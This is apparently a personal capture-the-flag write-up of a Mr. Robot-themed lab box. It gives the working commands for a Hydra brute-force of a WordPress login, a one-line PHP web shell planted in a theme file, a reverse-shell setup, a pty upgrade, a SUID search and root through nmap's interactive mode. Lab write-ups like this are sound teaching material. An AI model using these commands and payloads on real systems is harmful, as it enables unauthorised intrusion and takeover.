Recon



Kicked things off with a basic nmap scan:



nmap -sV -sC 10.48.xxx.xxx



Two ports open — 22 (SSH) and 80 (HTTP). Went to the site and found a blog with a bunch of embedded videos, which I quickly realized were just flavor/story content tied to the Mr. Robot theme, not actual clues. Classic misdirection.



Checked robots.txt next (old habit, always worth a look) and that's where things actually started moving:



key-1-of-3.txt — flag #1, just sitting there

fsocity.dic — a huge wordlist file, clearly meant for brute-forcing something down the line



Honestly this part felt too easy. Should've known the difficulty curve was about to go off a cliff.



Getting in



Turned out the site was running WordPress. Tried logging in and the error message on a failed attempt leaked a valid username — elliot.



So now I had a username and a giant wordlist. Only problem: fsocity.dic was 858,160 lines long, which is not something you want to brute-force with as-is unless you enjoy waiting. Deduped it:



sort -u fsocity.dic -o fsocity.dic



Down to 11,451 lines. Then pointed Hydra at the login form:



hydra -l elliot -P fsocity.dic <target\_ip> http-post-form "/wp-login.php:log=^USER^\&pwd=^PASS^:incorrect"



Took a few minutes, but it found the password: ER28-0652.



Code execution



Logged into wp-admin. Found the theme editor under Appearance → Editor, which just lets you edit PHP files straight from the browser (no sane person should allow this, but here we are). Picked 404.php and threw in:



php

system($\_GET\['cmd']);



Tested it with ?cmd=whoami and got daemon back. Command execution confirmed.



The reverse shell saga (this is where I lost two days of my life)



Having RCE felt like the hard part was over. It was not.



First attempt: ran a listener inside Kali through WSL and triggered a shell back to it. Nothing. No connection, no errors, just silence. Spent a genuinely embarrassing amount of time on this before I finally figured out why — my WSL instance was sitting on its own completely separate virtual network (172.22.x.x), while my actual VPN connection to the lab was only active on the Windows host side (192.168.146.x). WSL had zero route to the target. Confirmed it with ip a and a quick ping test that just timed out.



Once I realized that, the fix was to stop trying to run anything through WSL and just run the listener straight from Windows PowerShell instead — that's the side actually talking to the VPN. Tried a quick Python socket listener first, which half-worked: I could see output coming back, but nothing I typed went anywhere — turned out the script only ever reads from the socket, never writes to it, so it was never going to be interactive no matter what I did. Swapped to ncat (installed via Nmap for Windows) which handles both directions properly.



With the listener finally running correctly, pasted a copy of the well-known pentestmonkey PHP reverse shell into archive.php through the theme editor this time, pointed the IP at my VPN address, and just visited the file directly in the browser. Shell connected on the first try, which after two days felt almost anticlimactic.



The shell itself was pretty bare — no job control, output occasionally got jumbled. Fixed with the classic:



python -c 'import pty; pty.spawn("/bin/bash")'



That gives you a proper interactive terminal instead of a dumb pipe.



Privilege escalation



Poked around and found key-2-of-3.txt sitting in robot's home directory, locked down so only robot could read it. Right next to it was password.raw-md5 — an MD5 hash for that account. Ran it through crackstation.net and got the password back: abcdefghijklmnopqrstuvwxyz (not exactly Fort Knox).



Switched users:



su robot



Grabbed flag #2. Checked if robot had any sudo rights (sudo -l) — nope, nothing there. So went hunting for SUID binaries instead:



find / -perm -4000 -type f 2>/dev/null



/usr/local/bin/nmap stood out immediately. This box runs an old pre-5.x Nmap build that ships with an interactive mode — and since the binary itself was SUID root, shelling out from inside that interactive mode inherits root:



nmap --interactive

!sh



And just like that, root. Grabbed the last key from /root and called it done.

